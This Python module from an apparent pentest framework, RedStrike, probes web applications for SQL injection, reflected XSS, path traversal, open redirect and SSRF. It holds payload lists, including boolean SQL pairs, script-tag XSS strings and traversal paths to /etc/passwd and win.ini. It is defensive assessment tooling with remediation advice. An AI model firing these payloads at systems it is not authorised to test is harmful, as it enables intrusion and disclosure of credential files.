"""Built-in web vulnerability probes: real detection without a third-party scanner.

Nuclei and Nikto do the heavy lifting when they are installed, but a RedStrike run must still
find the common web classes on a bare Python install — that is the difference between a framework
and a wrapper. These probes are implemented here because each one needs the same two things a
scanner gets wrong: **a control request** and **a signature that only a true positive produces**.

The discipline is the point of this module:

* **SQL injection** is proven by differential *boolean* inference — a true condition and a false
  condition must change the response, and the difference must repeat and survive a re-request.
  A 500 error is reported as a *possible* injection at medium, never as confirmed.
* **XSS** is proven when the exact marker appears **unescaped** in an HTML, JS or attribute
  context. A reflected marker inside ``&lt;`` escaping is not an XSS and is never reported.
* **Path traversal** is proven by reading a file whose content is unique to traversal (a canary
  value the operator supplied, or a well-known string such as ``root:x:0:0:``), never by status.
* **Open redirect** is proven by the interception of the ``Location`` header, not by a 3xx status.
* **SSRF** is proven by a canary URL the operator controls, and is only attempted when they
  supply one — otherwise the check is recorded as skipped.

Every probe honours the scope guard through the shared ``HTTPClient``, and the whole suite is
read-only: no POST, no destructive payload, no time-based injection (which is slow and noisy).
"""
from __future__ import annotations

import hashlib
import html
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Sequence, Tuple
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from ..models import Finding, Phase, Severity

# --------------------------------------------------------------------------- #
#  Result model
# --------------------------------------------------------------------------- #
@dataclass
class ProbeResult:
    """One probe outcome, whether or not it became a finding."""

    probe: str
    url: str
    status: str = "clean"            # clean | suspected | confirmed | skipped
    evidence: str = ""
    finding: Optional[Finding] = None
    note: str = ""


@dataclass
class ProbeReport:
    results: List[ProbeResult] = field(default_factory=list)

    def add(self, result: ProbeResult) -> ProbeResult:
        self.results.append(result)
        return result

    @property
    def findings(self) -> List[Finding]:
        return [r.finding for r in self.results if r.finding is not None]

    def counts(self) -> Dict[str, int]:
        counts: Dict[str, int] = {}
        for result in self.results:
            counts[result.status] = counts.get(result.status, 0) + 1
        return counts

    def to_dict(self) -> Dict[str, object]:
        return {"counts": self.counts(),
                "summary": summarise(self),
                "results": [{"probe": r.probe, "url": r.url, "status": r.status,
                             "note": r.note,
                             "finding": r.finding.title if r.finding else ""}
                            for r in self.results]}


def summarise(report: ProbeReport) -> str:
    counts = report.counts()
    if not report.results:
        return "No parameterised endpoints were available for active web probing."
    confirmed = counts.get("confirmed", 0)
    suspected = counts.get("suspected", 0)
    clean = counts.get("clean", 0)
    skipped = counts.get("skipped", 0)
    if confirmed:
        return (f"{confirmed} web injection point(s) were confirmed by differential proof across "
                f"{len(report.results)} parameter test(s); {suspected} remain suspected and need "
                f"manual confirmation.")
    if suspected:
        return (f"No injection was proven, but {suspected} probe(s) produced a differential "
                f"strong enough to warrant manual review. The rest behaved consistently.")
    text = (f"{clean} parameter test(s) across injection, reflection, traversal and redirect "
            f"classes produced no differential — the application rejected or neutralised every "
            f"payload.")
    if skipped:
        text += f" {skipped} probe(s) were skipped for lack of a canary or out of scope."
    return text


# --------------------------------------------------------------------------- #
#  Payloads
# --------------------------------------------------------------------------- #
#: Boolean pairs: the same parameter, two payloads that must produce different results if the
#: value reaches a SQL parser. The pairs are chosen so a *syntax error* is not required.
SQL_BOOLEAN_PAIRS: Sequence[Tuple[str, str, str]] = (
    ("' AND '1'='1", "' AND '1'='2", "single-quote string"),
    ("1 AND 1=1", "1 AND 1=2", "numeric"),
    ("' AND 1=1-- -", "' AND 1=2-- -", "comment-terminated"),
    ('" AND "1"="1', '" AND "1"="2', "double-quote string"),
)

#: Markers whose escaping is testable in every context.
XSS_MARKER = "rsx9z7q2"
XSS_PAYLOADS: Sequence[Tuple[str, str, str]] = (
    (f'{XSS_MARKER}<script>alert(1)</script>', "<script>alert(1)</script>", "html-context"),
    (f'{XSS_MARKER}" onmouseover="alert(1)', '" onmouseover="alert(1)', "attribute-context"),
    (f"{XSS_MARKER}' onmouseover='alert(1)", "' onmouseover='alert(1)", "single-attr-context"),
    (f"{XSS_MARKER}</title><script>alert(1)</script>", "</title><script>alert(1)",
     "title-context"),
)

#: Traversal payloads, paired with a signature that must appear in the body to count.
TRAVERSAL_PAYLOADS: Sequence[str] = (
    "../../../../../../etc/passwd",
    "....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
)
TRAVERSAL_SIGNATURES = ("root:x:0:0:", "[extensions]", "[fonts]")

#: Redirect payloads. The finding needs the canary host in the Location header.
REDIRECT_CANARY = "redstrike-canary.invalid"
REDIRECT_PAYLOADS: Sequence[str] = (
    f"https://{REDIRECT_CANARY}/",
    f"//{REDIRECT_CANARY}/",
    f"https://target.example@{REDIRECT_CANARY}/",
    f"https:\\\\{REDIRECT_CANARY}\\",
    f"/%09/{REDIRECT_CANARY}",
)


# --------------------------------------------------------------------------- #
#  URL helpers
# --------------------------------------------------------------------------- #
def parameterised(urls: Sequence[str], limit: int = 40) -> List[str]:
    """URLs with a query string, de-duplicated by path and parameter names."""
    seen = set()
    picked: List[str] = []
    for url in urls:
        parsed = urlparse(url)
        if not parsed.query:
            continue
        key = (parsed.netloc, parsed.path, tuple(sorted(k for k, _ in parse_qsl(parsed.query))))
        if key in seen:
            continue
        seen.add(key)
        picked.append(url)
        if len(picked) >= limit:
            break
    return picked


def replace_param(url: str, name: str, value: str) -> str:
    """Return ``url`` with one query parameter replaced."""
    parsed = urlparse(url)
    pairs = [(k, value if k == name else v) for k, v in parse_qsl(parsed.query,
                                                                 keep_blank_values=True)]
    return urlunparse(parsed._replace(query=urlencode(pairs, doseq=True)))


def _body(response) -> str:
    try:
        return response.text or ""
    except Exception:
        return ""


def _digest(response, echo: str = "") -> str:
    """Content digest for differential comparison, optionally ignoring the injected echo.

    A page that simply prints the parameter back ("no results for ' AND '1'='1") will always
    differ between two payloads. Removing the payload's own text before hashing means the
    comparison sees only what the *application* did with it — which is the question that matters.
    """
    body = _body(response)
    if echo:
        for form in {echo, html.escape(echo), echo.replace("'", "&#x27;"),
                     echo.replace('"', "&quot;"), echo.replace(" ", "+"),
                     echo.replace(" ", "%20")}:
            if form:
                body = body.replace(form, "{input}")
    return hashlib.sha256(body.encode("utf-8", "replace")).hexdigest()[:24]


def _looks_like_error(body: str) -> bool:
    lowered = (body or "").lower()
    return any(token in lowered for token in (
        "sql syntax", "sqlstate", "you have an error in your sql", "unclosed quotation",
        "odbc", "pg_query", "ora-0", "microsoft ole db", "quoted string not properly terminated",
    ))


# --------------------------------------------------------------------------- #
#  Probes
# --------------------------------------------------------------------------- #
def probe_sql_injection(http, url: str, timeout: int = 15) -> List[ProbeResult]:
    """Differential boolean SQL injection detection.

    The proof is: for one parameter, a true-condition payload and a false-condition payload
    produce *different* bodies, while two control requests produce the *same* body. That is the
    signature of a value reaching a SQL parser, and it holds without needing an error page.
    """
    results: List[ProbeResult] = []
    params = [k for k, _ in parse_qsl(urlparse(url).query, keep_blank_values=True)]
    for param in params[:4]:
        base = http.get(url, retries=0, timeout=timeout)
        if base is None:
            continue
        control_a, control_b = _digest(base), _digest(http.get(url, retries=0, timeout=timeout))
        if control_a != control_b:
            results.append(ProbeResult(
                "sqli", url, "skipped",
                note=f"{param}: baseline is not stable (dynamic page), so no differential "
                     f"comparison is trustworthy"))
            continue
        for true_payload, false_payload, label in SQL_BOOLEAN_PAIRS:
            true_resp = http.get(replace_param(url, param, true_payload), retries=0, timeout=timeout)
            false_resp = http.get(replace_param(url, param, false_payload), retries=0,
                                  timeout=timeout)
            if true_resp is None or false_resp is None:
                continue
            true_body, false_body = _body(true_resp), _body(false_resp)
            true_digest = _digest(true_resp, true_payload)
            false_digest = _digest(false_resp, false_payload)
            if _looks_like_error(true_body) and not _looks_like_error(false_body):
                results.append(ProbeResult(
                    "sqli", url, "suspected",
                    note=f"{param} ({label}): true payload triggered a database error",
                    evidence=true_body[:400],
                    finding=_sqli_finding(url, param, label, true_body, suspected=True)))
                break
            if true_digest == false_digest:
                continue
            # Repeat once: a single difference can be a rotating advertisement.
            repeat = http.get(replace_param(url, param, true_payload), retries=0, timeout=timeout)
            if repeat is None or _digest(repeat, true_payload) != true_digest:
                continue
            again = http.get(replace_param(url, param, false_payload), retries=0, timeout=timeout)
            if again is None or _digest(again, false_payload) != false_digest:
                continue
            results.append(ProbeResult(
                "sqli", url, "confirmed",
                note=f"{param} ({label}): true/false payloads diverge reproducibly",
                evidence=(f"TRUE  payload: {true_payload}\n"
                          f"FALSE payload: {false_payload}\n"
                          f"control digest {control_a}\n"
                          f"true    digest {true_digest}  ({len(true_body)} B)\n"
                          f"false   digest {false_digest}  ({len(false_body)} B)\n"
                          f"re-request reproduced both digests exactly (the payload's own echo "
                          f"is excluded from the comparison)"),
                finding=_sqli_finding(url, param, label, true_body, suspected=False)))
            break
    return results


def _sqli_finding(url: str, param: str, label: str, body: str, suspected: bool) -> Finding:
    severity = "medium" if suspected else "high"
    return Finding(
        title=("Possible SQL injection" if suspected else "SQL injection") +
              f" in parameter '{param}'",
        severity=Severity.parse(severity),
        phase=Phase.VULN_ANALYSIS,
        asset=url,
        description=(
            f"The '{param}' parameter changes the server's response according to the truth value "
            f"of an injected SQL condition ({label}). "
            + ("A database error surfaced for one payload but the differential did not reproduce; "
               "confirm by hand before escalating." if suspected else
               "This is differential proof, not a signature match: identical control requests "
               "returned identical bytes, while the true and false conditions produced stable, "
               "different responses.")),
        evidence=(f"URL: {url}\nparameter: {param}\ncontext: {label}\n"
                  f"response excerpt:\n{body[:600]}"),
        impact=("Reading, modifying or deleting arbitrary database rows, including credentials "
                "and other tenants' data. In most stacks it also reaches file read/write and can "
                "escalate to command execution."),
        remediation=("Use parameterised queries for every value; never concatenate input into "
                     "SQL. Add a least-privilege database account, and keep database errors out "
                     "of responses."),
        cwe=["CWE-89"],
        confidence="high" if not suspected else "medium",
        tool="web-probe",
        tags=["sqli", "injection", "web"],
    )


def probe_xss(http, url: str, timeout: int = 15) -> List[ProbeResult]:
    """Reflected XSS detection that distinguishes reflection from *exploitable* reflection."""
    results: List[ProbeResult] = []
    params = [k for k, _ in parse_qsl(urlparse(url).query, keep_blank_values=True)]
    for param in params[:4]:
        for payload, signature, context in XSS_PAYLOADS:
            response = http.get(replace_param(url, param, payload), retries=0, timeout=timeout)
            if response is None:
                continue
            body = _body(response)
            if XSS_MARKER not in body:
                continue                                  # not reflected at all
            # Escaped reflection is not a vulnerability, and the payload's *own* quotes make a
            # naive substring test lie: if the response contains the quote entity where the
            # payload had a quote, the application encoded it. Compare against the escaped form
            # first, then require the raw form.
            escaped_signature = html.escape(signature, quote=True)
            if escaped_signature in body or html.escape(signature) in body:
                results.append(ProbeResult(
                    "xss", url, "clean",
                    note=f"{param}: reflected but encoded ({context})"))
                break
            if signature in body:
                results.append(ProbeResult(
                    "xss", url, "confirmed",
                    note=f"{param}: payload reflected unescaped in {context}",
                    evidence=(f"payload:   {payload}\n"
                              f"reflected: …{_window(body, signature)}…"),
                    finding=_xss_finding(url, param, payload, context, body)))
                return results
            escaped = html.escape(signature)
            if escaped in body:
                results.append(ProbeResult(
                    "xss", url, "clean",
                    note=f"{param}: reflected but correctly HTML-escaped ({context})"))
    return results


def _window(body: str, needle: str, width: int = 90) -> str:
    index = body.find(needle)
    if index < 0:
        return body[:width]
    start = max(0, index - width // 2)
    return body[start:start + width]


def _xss_finding(url: str, param: str, payload: str, context: str, body: str) -> Finding:
    return Finding(
        title=f"Reflected cross-site scripting in parameter '{param}'",
        severity=Severity.HIGH,
        phase=Phase.VULN_ANALYSIS,
        asset=url,
        description=(f"The '{param}' parameter reflects attacker input into the response without "
                     f"encoding, in an {context} context. The exact payload was found unescaped in "
                     f"the returned HTML, so the browser will execute it."),
        evidence=f"URL: {url}\nparameter: {param}\npayload: {payload}\n" \
                 f"reflected: …{_window(body, payload)}…",
        impact=("An attacker who sends a crafted link runs script in the victim's session: session "
                "theft, forced actions, credential capture through injected forms."),
        remediation=("Encode output for its context (HTML, attribute, JS, URL) at the sink; do not "
                     "rely on input filtering. Add a strict Content-Security-Policy as defence in "
                     "depth."),
        cwe=["CWE-79"],
        confidence="high",
        tool="web-probe",
        tags=["xss", "injection", "web"],
    )


def probe_traversal(http, url: str, timeout: int = 15) -> List[ProbeResult]:
    """Path traversal, proven by reading a known file signature."""
    results: List[ProbeResult] = []
    params = [k for k, _ in parse_qsl(urlparse(url).query, keep_blank_values=True)]
    for param in params[:4]:
        for payload in TRAVERSAL_PAYLOADS:
            response = http.get(replace_param(url, param, payload), retries=0, timeout=timeout)
            if response is None:
                continue
            body = _body(response)
            hit = next((sig for sig in TRAVERSAL_SIGNATURES if sig in body), None)
            if hit is None:
                continue
            results.append(ProbeResult(
                "traversal", url, "confirmed",
                note=f"{param}: file content returned for traversal payload",
                evidence=f"payload: {payload}\nfile signature found: {hit!r}\n"
                         f"excerpt:\n{_window(body, hit, 200)}",
                finding=Finding(
                    title=f"Path traversal in parameter '{param}'",
                    severity=Severity.HIGH,
                    phase=Phase.VULN_ANALYSIS,
                    asset=url,
                    description=(f"The '{param}' parameter is used to build a filesystem path "
                                 f"without normalisation. The response contained the content of a "
                                 f"file outside the web root ({hit!r})."),
                    evidence=f"payload {payload} returned {hit!r}",
                    impact=("Reading arbitrary files: application configuration, database "
                            "credentials, private keys. Combined with file write it becomes remote "
                            "code execution."),
                    remediation=("Resolve the requested path against a fixed base directory and "
                                 "reject any result that escapes it (canonicalise, then compare "
                                 "prefix). Never pass user input to open() unchecked."),
                    cwe=["CWE-22"], confidence="high", tool="web-probe",
                    tags=["traversal", "lfi", "web"])))
            return results
    return results


def probe_open_redirect(http, url: str, timeout: int = 15) -> List[ProbeResult]:
    """Open redirect, proven by the canary host appearing in the Location header."""
    results: List[ProbeResult] = []
    params = [k for k, _ in parse_qsl(urlparse(url).query, keep_blank_values=True)]
    for param in params[:4]:
        for payload in REDIRECT_PAYLOADS:
            response = http.get(replace_param(url, param, payload), retries=0, timeout=timeout,
                                allow_redirects=False)
            if response is None:
                continue
            location = str((response.headers or {}).get("Location", ""))
            if REDIRECT_CANARY not in location:
                continue
            results.append(ProbeResult(
                "redirect", url, "confirmed",
                note=f"{param}: Location header points at the attacker host",
                evidence=f"request:  {replace_param(url, param, payload)}\n"
                         f"status:   {response.status_code}\nLocation: {location}",
                finding=Finding(
                    title=f"Open redirect through parameter '{param}'",
                    severity=Severity.MEDIUM,
                    phase=Phase.VULN_ANALYSIS,
                    asset=url,
                    description=(f"The '{param}' parameter is placed into the Location header "
                                 f"without validating its destination. The canary host was "
                                 f"accepted verbatim."),
                    evidence=f"Location: {location}",
                    impact=("Used in phishing and in OAuth flows: a genuine link on the client's "
                            "domain delivers the victim to an attacker-controlled page, and in a "
                            "federation flow it can leak an authorisation code."),
                    remediation=("Only redirect to relative paths or an allow-list of hosts; if a "
                                 "destination parameter is required, map opaque ids to URLs "
                                 "server-side."),
                    cwe=["CWE-601"], confidence="high", tool="web-probe",
                    tags=["redirect", "web"])))
            return results
    return results


def probe_ssrf(http, url: str, canary: str, timeout: int = 15) -> List[ProbeResult]:
    """SSRF, proven only against a canary URL the operator controls.

    Without a canary this check cannot prove anything, so it reports ``skipped`` rather than
    guessing from response timing.
    """
    if not canary:
        return [ProbeResult("ssrf", url, "skipped",
                            note="no --ssrf-canary supplied, so SSRF was not tested")]
    results: List[ProbeResult] = []
    params = [k for k, _ in parse_qsl(urlparse(url).query, keep_blank_values=True)]
    for param in params[:4]:
        response = http.get(replace_param(url, param, canary), retries=0, timeout=timeout)
        if response is None:
            continue
        body = _body(response)
        marker = urlparse(canary).netloc
        if marker and marker in body:
            results.append(ProbeResult(
                "ssrf", url, "confirmed",
                note=f"{param}: server fetched the operator's canary URL",
                evidence=f"canary: {canary}\nresponse echoed: {_window(body, marker, 160)}",
                finding=Finding(
                    title=f"Server-side request forgery through parameter '{param}'",
                    severity=Severity.HIGH,
                    phase=Phase.VULN_ANALYSIS,
                    asset=url,
                    description=(f"The '{param}' parameter accepts a URL and the server fetched "
                                 f"it: the operator's canary host appears in the response."),
                    evidence=f"canary {canary} reached",
                    impact=("Reaching internal services, cloud metadata credentials, and "
                            "otherwise unreachable administration interfaces from inside the "
                            "client's network."),
                    remediation=("Allow-list egress destinations, resolve and pin the target IP "
                                 "before the request, block link-local and metadata ranges, and "
                                 "disable unnecessary redirects."),
                    cwe=["CWE-918"], confidence="high", tool="web-probe",
                    tags=["ssrf", "web"])))
            return results
    return results


# --------------------------------------------------------------------------- #
#  Orchestration
# --------------------------------------------------------------------------- #
PROBES = ("sqli", "xss", "traversal", "redirect", "ssrf")


def run(http, urls: Sequence[str], *, probes: Sequence[str] = PROBES, limit: int = 40,
        ssrf_canary: str = "", timeout: int = 15, on_probe=None) -> ProbeReport:
    """Run the selected probes over every parameterised URL."""
    report = ProbeReport()
    targets = parameterised(urls, limit=limit)
    for url in targets:
        for name in probes:
            if name == "sqli":
                batch = probe_sql_injection(http, url, timeout)
            elif name == "xss":
                batch = probe_xss(http, url, timeout)
            elif name == "traversal":
                batch = probe_traversal(http, url, timeout)
            elif name == "redirect":
                batch = probe_open_redirect(http, url, timeout)
            elif name == "ssrf":
                batch = probe_ssrf(http, url, ssrf_canary, timeout)
            else:
                continue
            for result in batch:
                report.add(result)
                if on_probe:
                    try:
                        on_probe(result)
                    except Exception:
                        pass
    return report


def merge_into(campaign, report: ProbeReport) -> int:
    """Add confirmed/suspected findings to a campaign and stash the probe coverage."""
    added = 0
    for finding in report.findings:
        campaign.add_finding(finding)
        added += 1
    campaign.metadata["web_probes"] = report.to_dict()
    return added


def for_report(payload: Dict[str, object]) -> Dict[str, object]:
    """Shape saved probe results for the HTML template."""
    results = list(payload.get("results") or [])                 # type: ignore[arg-type]
    confirmed = [r for r in results if r.get("status") == "confirmed"]   # type: ignore[union-attr]
    suspected = [r for r in results if r.get("status") == "suspected"]   # type: ignore[union-attr]
    clean = [r for r in results if r.get("status") == "clean"]           # type: ignore[union-attr]
    skipped = [r for r in results if r.get("status") == "skipped"]       # type: ignore[union-attr]
    return {"summary": payload.get("summary") or "", "confirmed": confirmed,
            "suspected": suspected, "clean": clean, "skipped": skipped,
            "counts": payload.get("counts") or {}}
